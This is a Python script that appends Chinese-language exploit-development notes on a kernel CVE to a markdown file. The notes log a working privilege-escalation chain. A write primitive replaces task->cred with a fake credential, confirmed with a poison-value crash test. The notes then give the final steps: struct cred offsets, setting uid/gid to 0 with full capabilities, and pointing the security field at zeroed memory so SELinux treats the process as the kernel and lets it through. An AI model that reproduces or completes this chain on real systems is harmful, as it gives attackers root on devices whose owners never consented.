p = r"work\cve-2026-43499-revisit.md"
s = open(p, encoding='utf-8', newline='').read()

add = """
### 22.10 第 36 轮：**cred 指针替换已被证明**（差最后一步：假 cred 的内容）

按方案 A（让 `owner_task` write-once，只由 witness 写入）修掉"改错 task"的问题后：

```
[p1] witness owner task=0xffffff83324d1e80
arm_child pc=ffffff8033dc1080            target=ffffff83324d26a0 (= task+0x820 ✓)
[route] route_done status=0 clean=1/1 step=0
```

**目标与 cred 字段精确对齐**（`0x1e80 + 0x820 = 0x26a0` ✓），写入值 = 页内假 cred
（`base+0x1080` ✓）。但 witness 仍报 `uid=2000`。

用毒值做差分（`GLK_PARENT_RAW=dead000000009000`，即把 cred 指针写成毒地址）：

* 结果 **DIED** ⇒ **store 确实写到了 `task->cred`**
  （cred 指针被写坏 ⇒ witness 下次取 cred ⇒ panic）✓✓✓

⇒ **"改 cred 指针"这条链已经打通**；uid 没变的原因只剩一个：
**页内 `0x1080` 处的假 cred 内容不对**（`fill_profile_cred_copy` 是按 W2 的
cap_effective 需求填的，未必把 `uid/euid/gid/fsuid` 置 0）。

### 22.11 最后一步（很小）

1. dump 页内 `0x1080..0x10C0`（用户态可读），核对 `struct cred` 的
   `usage/uid/gid/euid/egid/fsuid/fsgid/cap_*` 各字段偏移与取值；
2. 需要的偏移（本机 profile 已有 `credential.caps_offset`）：
   `usage+0x00`、`uid+0x04`、`gid+0x08`、`euid+0x18`、`egid+0x1c`、
   `fsuid+0x20`、`fsgid+0x24`、`cap_inheritable+0x28`、`cap_permitted+0x30`、
   `cap_effective+0x38`、`cap_bset+0x40`、`cap_ambient+0x48`；
3. 直接把 `0x1080` 处写成"usage=0x100、uid/gid 全 0、cap 全 0x1ffffffffff"，
   `security` 指向页内一块清零区（sid=0 ⇒ kernel SID，SELinux 放行）；
4. 再跑一次，witness 应报 `uid=0`。
"""

anchor = "\n---\n\n## 8. 上机前的现实状态"
if '### 22.10' not in s:
    s = s.replace(anchor, add + anchor, 1) if anchor in s else s + add
    open(p, 'w', encoding='utf-8', newline='').write(s)
    print('inserted 22.10/22.11')
else:
    print('already')
